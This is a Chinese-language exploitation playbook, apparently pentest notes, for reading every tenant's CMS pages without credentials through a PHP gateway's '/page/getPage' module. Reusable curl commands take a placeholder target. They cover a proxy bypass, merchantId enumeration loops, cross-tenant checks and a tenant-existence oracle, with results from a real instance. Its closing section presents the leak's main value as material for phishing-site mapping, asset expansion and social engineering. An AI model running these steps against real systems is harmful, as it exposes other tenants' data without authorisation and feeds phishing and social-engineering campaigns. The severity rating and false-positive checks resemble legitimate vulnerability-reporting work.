# /page/getPage 零鉴权跨租户读取全部 CMS 页面正文

## 0. 前置条件

- 目标为 **module 参数路由的 PHP 网关**：`POST /api/v1/index.php`，`application/x-www-form-urlencoded`，响应统一包裹 `{"status":"SUCCESS|ERROR","data":...,"timestamp":"...","runTime":N}`。
- 零账号、零 Cookie、零 token、零 captcha；只需目标可达。
- **必须 `curl --noproxy '*'` 直连**：该类目标经平台/本机代理会被 TLS 中断或改写响应，是本病最常见假阴性来源。
- 串行 ≥2s，**全程只读**；不要碰任何写接口。

## 1. 指纹与基线：module 已注册且零凭据可读

```bash
T=https://<TARGET>
curl -s --noproxy '*' -X POST "$T/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/page/getPage" -o p1.json -w '%{http_code} %{size_download}\n'
```

命中：HTTP 200，`data` 为页面对象数组。每个元素键为：

```
id, pageUrl, pageTitle, metaDesc, metaTag, html, css
```

`html` + `css` 是完整正文与样式（服务端原样返回，未压缩/未裁剪）。本实例：21 个元素 / 500915B。

判读：
- 108B `{"status":"ERROR","data":{"message":"Invalid Action!"}}` → module 未注册 / 前缀或大小写不对。
- 返回 HTML/SPA 壳 → 打错入口或被代理改写。

## 2. 单页定向：证明 pageId 被服务端真实解析

```bash
curl -s --noproxy '*' -X POST "$T/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/page/getPage&pageId=<PAGE_ID>" -o p2.json -w '%{http_code} %{size_download}\n'
```

- 命中：`data` 为单元素 list，`id` 与传入一致（本实例 pageId=39053 → 7773B）。
- 不存在 pageId（如 99999999）→ 200 / 83B / `data=[]`（空 list，不是报错）。

这一步是后面跨租户结论的**能力锚点**：先证明参数被真实解析，才能把「换 merchantId 有效」归因为租户维度。

## 3. 跨租户主判据：只换 merchantId

```bash
for MID in <MID_A> <MID_B> <MID_C>; do
  curl -s --noproxy '*' -X POST "$T/api/v1/index.php" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data "module=/page/getPage&merchantId=$MID" \
    -o "page_$MID.json" -w "$MID http=%{http_code} bytes=%{size_download}\n"
  jq -r '"pages="+(.data|length|tostring)' "page_$MID.json"
  sleep 2
done
```

命中：每个 merchantId 返回**该租户自己的**页面集合，页数与体积互不相同。本实例 20 个真实租户抽样 17 个命中，页数分布 1/2/2/3/4/5/5/7/8/12/14/16/17/19/20/21/80，最大 80 页 / 1794508B。

补充判读：用 `jq -r '.data[].pageTitle'` 对比不同 merchantId 的标题集合；出现互不相同的品牌/业务页标题即租户维度成立，不是同一份缓存。

## 4. 反向对照（必做）：隔离维度是 merchantId，不是 pageId

```bash
# A 租户的 pageId 配 B 租户的 merchantId —— 期望空 list
curl -s --noproxy '*' -X POST "$T/api/v1/index.php" \
  -d "module=/page/getPage&merchantId=<MID_B>&pageId=<PAGE_ID_OF_A>" -o x1.json -w '%{size_download}\n'
# B 租户的 pageId 配 A 租户的 merchantId —— 期望空 list
curl -s --noproxy '*' -X POST "$T/api/v1/index.php" \
  -d "module=/page/getPage&merchantId=<MID_A>&pageId=<PAGE_ID_OF_B>" -o x2.json -w '%{size_download}\n'
# 同租户同 pageId —— 期望命中
curl -s --noproxy '*' -X POST "$T/api/v1/index.php" \
  -d "module=/page/getPage&merchantId=<MID_B>&pageId=<PAGE_ID_OF_B>" -o x3.json -w '%{size_download}\n'
```

本实例（双向各两组）：
- 50307 + pageId=218（属 1050）→ 200 / 83B / `data=[]`
- 1050 + pageId=39053（属 50307）→ 200 / 83B / `data=[]`
- 50333 + pageId=39053 → 200 / 83B / `data=[]`
- 50307 + pageId=5548（属 50333）→ 200 / 83B / `data=[]`
- 对照 1050 + pageId=218 → 200 / 9806B / `data=list[1]` 命中

判据：交叉组合必须为空 list，同租户组合必须命中。**若交叉也命中 → 你遇到的是 pageId 维度 IDOR（另一条结论），不要套用本条。**

## 5. 租户参数边界（三态，用于判定扫描有效性）

| 输入 | 回执 | 含义 |
|---|---|---|
| merchantId 缺省 / 空串 / `"0"` | 返回默认租户的页面集合（本实例 21 页 / 500915B） | 默认租户由服务端写下，**不是调用者决定**；不能拿它当"遍历到 0 号租户" |
| merchantId = 存在但无页面（本实例 1020/1200/1300） | 200 / 83B / `data=[]` | 租户存在、无页面 |
| merchantId = 不存在（本实例 99999） | 200 / 110B `{"status":"ERROR","data":{"message":"Invalid Merchant."}}` | 租户不存在 |

三个分支互斥且稳定，可直接当作「哪些 merchantId 是真实运营租户」的高质量 oracle（比短信验证码类 oracle 更直接，一次请求即出页面正文）。

## 6. 未发布 / 内部痕迹判定

在返回集里筛 `pageUrl` 与 `pageTitle` 的异常值：

- 空 `pageUrl`、`test` / `testttt` / `testblog` / `testing`、`operating entity` 一类语义 → 后台草稿/测试页；
- 把 `data[].pageUrl` 与前端 bundle 里的路由表做差集：**不在前端路由中出现的页面 = 前端不引用的后台留存页**。

本实例 21 页中仅 4 页出现在前端 bundle 路由里，其余 17 页为前端不引用页，其中包含 `pageTitle="test't't"`（html 长度 2）、`pageUrl="operating entity"`（html 长度 3）等未发布残留。这一条是「读取面越过已发布边界」的直接证据，务必写进报告。

## 7. 写面阴性对照（避免误报存储型 XSS）

```bash
curl -s --noproxy '*' -X POST "$T/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/page/updatePage&pageId=<PAGE_ID>&pageTitle=zzqxmarker" \
  -w '\n[%{http_code} %{size_download}]\n'
```

→ 200 / 108B `{"status":"ERROR","data":{"message":"Invalid Access!"}}`

前端 page view 确实把服务端内容原样注入 DOM：

```js
$.post("/page/getPage",{pageId:n},function(t){
  t=t[0], e.$el.html("<style scoped>"+t.css+"</style>"+t.html), MainView.changeRoute(e)
})
```

即 `html`/`css` 进 jQuery `$el.html()`（等价 innerHTML）、`pageTitle` 进 `document.title`、`metaDesc` 进 meta 属性。**但唯一注册的写动作 `/page/updatePage` 恒回 `Invalid Access!`，无免鉴权写口 → 存储型 output encoding / XSS 不成立。** 结论只能按只读信息泄露定级，不要再花时间找写口。

## 8. 判据汇总

1. 无参数 `module=/page/getPage` → 200 + `status=SUCCESS` + `data[]` 元素含 `html`/`css`/`pageTitle`。
2. `pageId` 单页定向命中（id 回显一致）；不存在的 pageId → 83B 空 list。
3. 换 `merchantId` 后页数/体积/标题集合变化，且 ≥2 个租户互不相同。
4. 交叉 `pageId`+`merchantId` 双向均为空 list（区分于 pageId 维度 IDOR）。
5. `merchantId=99999` → `Invalid Merchant.`（证明参数门真实存在，命中不是万能兜底）。
6. `module=/page/updatePage` → `Invalid Access!`（写面无缺口）。

## 9. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 全部 `000` / TLS EOF / 超时 | 走了代理；必须 `--noproxy '*'`（本类目标代理侧 TLS 中断是典型假阴性） |
| 108B `Invalid Action!` | module 未注册或前缀/大小写不同；先用同网关其它模块（如 `/merchants/getPublicInfo`）确认网关本身可达 |
| 110B `Invalid Merchant.` | merchantId 不存在（或该实现要求先有有效会话）→ 换真实租户号 |
| 83B 空 list | 该租户确实无页面，或 pageId 不属于该租户（见第 4 节），不是失败 |
| 所有 merchantId 返回同一份、逐字节相同 | 该实现不按租户分流 → **本条结论证伪**，转 pageId 维度继续测 |
| 429 / 连接被重置 | 串行 ≥2s，降低频率；本接口单发即可出全量，不需要密集遍历 |
| 想报存储型 XSS | 写面恒 `Invalid Access!`，无免鉴权写口；不要报 |

## 10. 影响与后续用法

**定级 medium**：零凭据跨租户读取全部品牌站点的 CMS 正文（html + css + pageTitle + metaDesc + metaTag），包含未发布草稿与后台录入痕迹。

横向价值（本条真正的杀伤点）：
- 一次返回运营方的**品牌网络清单**（各租户页面中出现的合作/跳转域名）与**官方联系邮箱** → 可直接用于钓鱼站点映射、资产扩线、社工素材；
- 免鉴权 + 单请求全量 → 可作为「真实运营租户清单」的强 oracle，用于挑选资金面差异、活动差异、注册闸门差异的对比对象；
- 页面内容本身不入用户个人数据、不入资金数据，故不提高至 high。

**证伪条件**：`module=/page/getPage` 在不传 pageId 时返回 `Invalid Action!` / `Invalid Access!`；或换 merchantId 后响应体与默认租户逐字节相同（不存在租户维度）。实测 20 个租户得到 17 组互不相同的品牌内容，故本结论成立。